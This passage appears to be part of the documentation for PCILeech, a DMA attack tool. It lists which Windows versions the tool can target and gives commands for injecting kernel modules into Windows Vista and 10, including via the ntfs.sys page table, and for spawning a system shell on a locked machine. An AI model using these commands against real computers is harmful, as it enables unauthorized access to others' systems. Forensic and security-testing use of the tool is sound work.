PCILeech is able to target 64-bit Windows versions with varying degrees of success. PCILeech is not able to target 32-bit WIndows versions, Windows XP, or secure operating system parts (secure kernel) on systems already booted running Virtualization based secure.

**Examples:**

Load a kernel module into Windows Vista by using the default memory scan technique.
* ` pcileech kmdload -kmd winvistax64 `

Load a kernel module into Windows 10. Compatible with VBS/VTL0 only if "Protection of Code Integrity" is not enabled.
* ` pcileech kmdload -kmd WIN10_X64 `

Load a kernel module into Windows 10 by targeting the page table of the ntfs.sys driver signed on 2016-03-29.
* ` pcileech kmdload -kmd win10x64_ntfs_20160329 -pt `

Spawn a system shell on the target system (system needs to be locked and kernel module must be loaded). In this example the kernel module is loaded at address: 0x7fffe000.
* ` pcileech wx64_pscmd -kmd 0x7fffe000 `

In addition to the examples below please find additional built-in commands and Windows compatible implants starting with wx64 when executing `pcileech` without any parameters.